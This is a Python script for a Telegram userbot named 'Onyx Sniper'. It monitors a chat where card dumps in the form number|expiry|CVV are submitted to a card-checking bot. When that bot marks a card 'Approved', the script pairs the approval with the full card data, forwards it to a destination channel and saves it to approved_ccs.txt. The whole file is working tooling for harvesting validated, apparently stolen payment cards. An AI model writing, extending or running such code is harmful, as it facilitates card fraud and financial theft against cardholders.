import os
import sys
import re
import asyncio
import threading
from flask import Flask
from dotenv import load_dotenv
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.errors import FloodWaitError

load_dotenv()
API_ID = int(os.getenv("API_ID", "0"))
API_HASH = os.getenv("API_HASH", "")
STRING_SESSION = os.getenv("STRING_SESSION", "")
BOT_NAME = os.getenv("BOT_NAME", "Sorano San")
TXT_FILE = "approved_ccs.txt"

# --- FIX FOR TELEGRAM ID VS USERNAME ---
SOURCE_CHAT_RAW = os.getenv("SOURCE_CHAT", "0")
DESTINATION_RAW = os.getenv("DESTINATION", "")

# Convert to int if it's a numeric ID (starts with -100...)
SOURCE_CHAT = int(SOURCE_CHAT_RAW) if SOURCE_CHAT_RAW.lstrip("-").isdigit() else SOURCE_CHAT_RAW
DESTINATION = int(DESTINATION_RAW) if DESTINATION_RAW.lstrip("-").isdigit() else DESTINATION_RAW

if not API_ID or not API_HASH or not STRING_SESSION:
    print("[!] Missing API credentials or StringSession")
    sys.exit(1)

# --- FLASK KEEP-ALIVE ---
app = Flask(__name__)
@app.route('/')
def health_check():
    return "Onyx Sniper is alive", 200
def run_web_server():
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 10000)))

# --- TELEGRAM CLIENT ---
client = TelegramClient(
    StringSession(STRING_SESSION), API_ID, API_HASH, 
    connection_retries=10, retry_delay=5
)
message_queue = asyncio.Queue()
cc_cache = {}
cc_pattern = re.compile(r'(\d{13,16}\|\d{2}\|\d{2,4}\|\d{3,4})')

async def queue_worker():
    while True:
        item = await message_queue.get()
        try:
            if item["type"] == "approved":
                final_text = (
                    f"🔥 **FULL CC:**\n`{item['full_cc']}`\n\n"
                    f"✅ **CHECK COMPLETED:**\n{item['bot_text']}"
                )
                await client.send_message(DESTINATION, final_text, parse_mode='markdown')
                print(f"[+] Sent APPROVED result to channel")

                match = cc_pattern.search(item['full_cc'])
                if match:
                    clean_cc = match.group(1)
                    with open(TXT_FILE, "a") as f:
                        f.write(f"{clean_cc}\n")
                    print(f"[+] Saved to txt: {clean_cc}")
            
            await asyncio.sleep(2.5) 

        except FloodWaitError as e:
            print(f"[-] FloodWait {e.seconds}s. Sleeping...")
            await asyncio.sleep(e.seconds + 2)
            await message_queue.put(item) 
        except Exception as e:
            print(f"[-] Error sending: {e}")
        finally:
            message_queue.task_done()

async def main():
    print("[*] Starting Telegram client...")
    try:
        await client.connect()
    except Exception as e:
        print(f"[!] Connection Error: {e}")
        return

    if not await client.is_user_authorized():
        print("[!] Session string is invalid or expired.")
        return

    print("[*] Logged in. Resolving chats...")
    try:
        source_entity = await client.get_entity(SOURCE_CHAT)
        print(f"[*] Locked onto SOURCE: {source_entity.title} ({source_entity.id})")
        
        # Resolve destination to ensure it works before sniping
        dest_entity = await client.get_entity(DESTINATION)
        print(f"[*] Locked onto DESTINATION: {dest_entity.title} ({dest_entity.id})")
    except Exception as e:
        print(f"[!] FATAL: Could not resolve chats. Error: {e}")
        return

    @client.on(events.NewMessage(chats=source_entity.id))
    async def cache_dump(event):
        text = event.raw_text or ""
        if "/bt" in text.lower() or "/chk" in text.lower() or "|" in text:
            if event.sender and event.sender.first_name == BOT_NAME:
                return
            cc_cache[event.message.id] = text
            print(f"[*] Cached raw dump: {event.message.id}")

    @client.on(events.MessageEdited(chats=source_entity.id))
    async def catch_edit(event):
        sender = await event.get_sender()
        if sender and sender.first_name == BOT_NAME:
            text = event.raw_text
            if text and "Status: Approved" in text and "SUSPECTED" not in text and "Declined" not in text:
                full_cc = "Not found"
                if event.message.reply_to_msg_id and event.message.reply_to_msg_id in cc_cache:
                    full_cc = cc_cache[event.message.reply_to_msg_id]
                
                await message_queue.put({
                    "type": "approved", 
                    "msg_id": event.message.id, 
                    "full_cc": full_cc,
                    "bot_text": text
                })

    print("[*] Sniper Active! Waiting for hits...")
    asyncio.create_task(queue_worker())
    await client.run_until_disconnected()

if __name__ == "__main__":
    threading.Thread(target=run_web_server, daemon=True).start()
    asyncio.run(main())
